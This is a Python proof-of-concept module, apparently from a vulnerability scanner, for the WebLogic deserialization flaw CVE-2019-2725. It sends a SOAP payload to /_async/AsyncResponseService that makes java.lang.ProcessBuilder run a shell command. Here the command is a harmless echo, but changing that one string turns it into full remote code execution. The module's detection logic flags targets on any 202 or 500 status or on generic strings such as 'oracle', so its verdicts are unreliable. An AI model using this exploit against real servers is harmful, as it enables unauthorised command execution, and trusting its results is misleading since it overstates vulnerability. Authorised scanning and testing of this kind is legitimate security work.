"""
CVE-2019-2725 Weblogic 反序列化漏洞 POC
"""
from typing import Dict, Tuple
from pocs.base_poc import BasePoc
from utils.logger import setup_logger

logger = setup_logger(__name__)


class CVE_2019_2725(BasePoc):
    """CVE-2019-2725 漏洞验证"""
    
    def __init__(self, target: str, timeout: int = 10):
        """
        初始化 CVE-2019-2725 POC
        
        Args:
            target: 目标地址
            timeout: 超时时间
        """
        super().__init__(target, timeout)
        self.cve_id = "CVE-2019-2725"
        self.vuln_name = "Weblogic 反序列化远程代码执行漏洞"
    
    def generate_payload(self) -> str:
        """
        生成包含 work:WorkContext 标签的恶意 XML 数据包
        
        Returns:
            str: XML 载荷
        """
        payload = '''<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Header>
    <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
      <java version="1.8.0" class="java.beans.XMLDecoder">
        <void class="java.lang.ProcessBuilder">
          <array class="java.lang.String" length="3">
            <void index="0">
              <string>cmd</string>
            </void>
            <void index="1">
              <string>/c</string>
            </void>
            <void index="2">
              <string>echo CVE-2019-2725-TEST</string>
            </void>
          </array>
          <void method="start"/>
        </void>
      </java>
    </work:WorkContext>
  </soapenv:Header>
  <soapenv:Body/>
</soapenv:Envelope>'''
        
        return payload
    
    def verify(self) -> Tuple[bool, Dict]:
        """
        验证 CVE-2019-2725 漏洞
        
        检测逻辑：
        1. 向 /_async/AsyncResponseService 发送 POST 请求
        2. 检查 HTTP 状态码是否为 202 或 500
        3. 深度解析响应体，检查是否包含 Weblogic 报错堆栈信息
        
        Returns:
            Tuple[bool, Dict]: (是否漏洞, 详细信息)
        """
        logger.info(f"[POC] 开始检测 {self.target} - {self.cve_id}")
        
        # 生成载荷
        payload = self.generate_payload()
        
        # 设置请求头
        headers = {
            'Content-Type': 'text/xml;charset=UTF-8',
            'SOAPAction': ''
        }
        
        # 发送请求到漏洞端点
        response = self._send_request(
            method="POST",
            path="/_async/AsyncResponseService",
            data=payload,
            headers=headers,
            use_https=False
        )
        
        if not response:
            # 尝试 HTTPS
            response = self._send_request(
                method="POST",
                path="/_async/AsyncResponseService",
                data=payload,
                headers=headers,
                use_https=True
            )
        
        if not response:
            logger.warning(f"[POC] {self.target} - 无法连接")
            return False, {"error": "无法连接目标"}
        
        # 检查状态码
        status_code = response.status_code
        response_text = response.text
        
        # Weblogic 漏洞特征
        weblogic_indicators = [
            "weblogic",
            "WebLogic",
            "bea",
            "BEA",
            "oracle",
            "Oracle",
            "java.lang",
            "java.io",
            "weblogic.servlet",
            "weblogic.work",
            "weblogic.xml",
            "WorkContext",
            "AsyncResponseService"
        ]
        
        # 判断逻辑
        is_vulnerable = False
        reason = ""
        
        # 1. 状态码检查
        if status_code in [202, 500]:
            is_vulnerable = True
            reason = f"状态码: {status_code}"
        
        # 2. 响应体特征检查
        response_lower = response_text.lower()
        found_indicators = []
        
        for indicator in weblogic_indicators:
            if indicator.lower() in response_lower:
                found_indicators.append(indicator)
        
        if found_indicators:
            is_vulnerable = True
            reason += f", 发现特征: {', '.join(found_indicators[:3])}"
        
        # 3. 检查特定错误信息
        error_patterns = [
            "java.lang",
            "weblogic.servlet",
            "weblogic.work",
            "WorkContext",
            "AsyncResponseService"
        ]
        
        for pattern in error_patterns:
            if pattern in response_text:
                is_vulnerable = True
                reason += f", 错误信息包含: {pattern}"
                break
        
        self.vulnerable = is_vulnerable
        
        result_info = {
            "target": self.target,
            "cve_id": self.cve_id,
            "vulnerable": is_vulnerable,
            "status_code": status_code,
            "reason": reason,
            "response_length": len(response_text),
            "indicators": found_indicators
        }
        
        if is_vulnerable:
            logger.warning(f"[POC] ✓ {self.target} 存在 {self.cve_id} 漏洞！")
            logger.warning(f"[POC]   原因: {reason}")
        else:
            logger.info(f"[POC] ✗ {self.target} 未发现 {self.cve_id} 漏洞")
        
        return is_vulnerable, result_info

